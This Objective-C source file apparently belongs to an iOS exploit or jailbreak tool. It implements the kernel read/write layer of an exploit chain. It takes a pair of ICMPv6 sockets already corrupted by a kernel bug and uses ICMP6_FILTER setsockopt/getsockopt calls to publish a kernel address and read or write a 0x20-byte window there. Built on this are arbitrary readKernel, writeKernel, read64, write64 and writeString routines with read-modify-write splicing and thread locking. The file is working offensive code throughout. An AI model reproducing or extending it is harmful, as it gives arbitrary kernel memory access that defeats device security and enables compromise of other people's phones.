//
//  AXDarkswordKRW.m
//  AXPro
//
//  Semantics follow the two evidence sources described in the header:
//    * publish the address on the control socket,
//    * move a 0x20-byte window on the rw socket,
//    * writes are read-modify-write so the other 0x18 bytes are preserved.
//

#import "AXDarkswordKRW.h"
#import "AXLog.h"

#import <pthread.h>
#import <sys/socket.h>
#import <netinet/in.h>
#import <netinet/ip6.h>
#import <netinet/icmp6.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>

const int AXKRWSocketLevel  = IPPROTO_ICMPV6;   // 58 == 0x3a
const int AXKRWSocketOption = ICMP6_FILTER;     // 18 == 0x12
const size_t AXKRWWindow    = 0x20;

@implementation AXDarkswordKRW {
    int _controlFD;
    int _rwFD;
    pthread_mutex_t _lock;
}

- (instancetype)init {
    if ((self = [super init])) {
        _controlFD = -1;
        _rwFD = -1;
        pthread_mutex_init(&_lock, NULL);
    }
    return self;
}

- (int)controlFD { return _controlFD; }
- (int)rwFD { return _rwFD; }
- (BOOL)isReady { return _controlFD >= 0 && _rwFD >= 0; }

#pragma mark - lifecycle

- (BOOL)adoptControlSocket:(int)controlFD rwSocket:(int)rwFD {
    if (controlFD < 0 || rwFD < 0) {
        return NO;
    }
    [self close];
    _controlFD = controlFD;
    _rwFD = rwFD;
    AXLogI(@"krw adopted sockets (control %d, rw %d)", controlFD, rwFD);
    return YES;
}

- (BOOL)openLocalPairWithError:(NSError **)error {
    int control = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
    int rw = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
    if (control < 0 || rw < 0) {
        if (control >= 0) close(control);
        if (rw >= 0) close(rw);
        if (error) {
            *error = [NSError errorWithDomain:NSPOSIXErrorDomain code:errno userInfo:@{
                NSLocalizedDescriptionKey: @"socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6) failed",
            }];
        }
        return NO;
    }
    // Without the kernel primitive these sockets exist but do not answer the
    // option exchange; the first read will simply fail.
    return [self adoptControlSocket:control rwSocket:rw];
}

- (void)close {
    if (_controlFD >= 0) {
        close(_controlFD);
        _controlFD = -1;
    }
    if (_rwFD >= 0) {
        close(_rwFD);
        _rwFD = -1;
    }
}

#pragma mark - exchange

- (BOOL)setTargetKernelAddress:(uint64_t)address {
    if (!self.isReady) {
        return NO;
    }
    uint8_t control[AXKRWWindow];
    memset(control, 0, sizeof control);
    memcpy(control, &address, sizeof address);

    int result = setsockopt(_controlFD, AXKRWSocketLevel, AXKRWSocketOption,
                            control, (socklen_t)sizeof control);
    if (result != 0) {
        AXLogD(@"setTargetKernelAddress(%#llx) failed: %s", address, strerror(errno));
        return NO;
    }
    return YES;
}

- (BOOL)readWindow:(void *)buffer size:(size_t)size {
    if (!self.isReady || !buffer || size == 0 || size > AXKRWWindow) {
        return NO;
    }
    socklen_t length = (socklen_t)size;
    int result = getsockopt(_rwFD, AXKRWSocketLevel, AXKRWSocketOption, buffer, &length);
    if (result != 0) {
        AXLogD(@"getsockopt window failed: %s", strerror(errno));
        return NO;
    }
    return length == (socklen_t)size;
}

- (BOOL)writeWindow:(const void *)buffer size:(size_t)size {
    if (!self.isReady || !buffer || size == 0 || size > AXKRWWindow) {
        return NO;
    }
    uint8_t window[AXKRWWindow];
    memset(window, 0, sizeof window);
    memcpy(window, buffer, size);

    int result = setsockopt(_rwFD, AXKRWSocketLevel, AXKRWSocketOption,
                            window, (socklen_t)sizeof window);
    if (result != 0) {
        AXLogD(@"setsockopt window failed: %s", strerror(errno));
        return NO;
    }
    return YES;
}

#pragma mark - address + length API

- (BOOL)readKernel:(uint64_t)address into:(void *)buffer size:(size_t)size {
    if (!buffer || size == 0) {
        return NO;
    }
    pthread_mutex_lock(&_lock);
    BOOL ok = YES;
    uint8_t *cursor = (uint8_t *)buffer;
    for (size_t done = 0; done < size; done += AXKRWWindow) {
        size_t chunk = MIN(AXKRWWindow, size - done);
        if (![self setTargetKernelAddress:address + done] ||
            ![self readWindow:cursor + done size:chunk]) {
            ok = NO;
            break;
        }
    }
    pthread_mutex_unlock(&_lock);
    return ok;
}

- (BOOL)writeKernel:(uint64_t)address from:(const void *)buffer size:(size_t)size {
    if (!buffer || size == 0) {
        return NO;
    }
    pthread_mutex_lock(&_lock);
    BOOL ok = YES;
    const uint8_t *cursor = (const uint8_t *)buffer;
    for (size_t done = 0; done < size; done += AXKRWWindow) {
        size_t chunk = MIN(AXKRWWindow, size - done);
        if (![self setTargetKernelAddress:address + done]) {
            ok = NO;
            break;
        }
        if (chunk == AXKRWWindow) {
            // full window: no need to preserve neighbours
            if (![self writeWindow:cursor + done size:chunk]) {
                ok = NO;
                break;
            }
        } else {
            // partial window: read the live 0x20 back, splice, write the whole
            // window (early_kwrite64 does the same). Writing a half-filled buffer
            // would clobber the 0x18 neighbouring bytes.
            uint8_t window[AXKRWWindow];
            if (![self readWindow:window size:AXKRWWindow]) {
                ok = NO;
                break;
            }
            memcpy(window, cursor + done, chunk);
            if (![self writeWindow:window size:AXKRWWindow]) {
                ok = NO;
                break;
            }
        }
    }
    pthread_mutex_unlock(&_lock);
    return ok;
}

- (uint64_t)read64:(uint64_t)address {
    uint64_t value = 0;
    [self readKernel:address into:&value size:sizeof value];
    return value;
}

- (uint32_t)read32:(uint64_t)address {
    uint32_t value = 0;
    [self readKernel:address into:&value size:sizeof value];
    return value;
}

/// Read-modify-write of one 8-byte slot. It takes the same mutex as readKernel:/
/// writeKernel: because the target address lives in the control socket — releasing
/// the lock between "publish the address" and "write the window" lets another thread
/// publish a different address and this call then writes to the wrong kernel page.
- (BOOL)write64:(uint64_t)address value:(uint64_t)value {
    pthread_mutex_lock(&_lock);
    BOOL ok = NO;
    uint8_t window[AXKRWWindow];
    memset(window, 0, sizeof window);
    if ([self setTargetKernelAddress:address] &&
        [self readWindow:window size:AXKRWWindow]) {
        memcpy(window, &value, sizeof value);
        ok = [self writeWindow:window size:AXKRWWindow];
    }
    pthread_mutex_unlock(&_lock);
    return ok;
}

- (BOOL)writeString:(const char *)string at:(uint64_t)address {
    if (!string) {
        return NO;
    }
    return [self writeKernel:address from:string size:strlen(string) + 1];
}

- (void)dealloc {
    [self close];
    pthread_mutex_destroy(&_lock);
}

@end
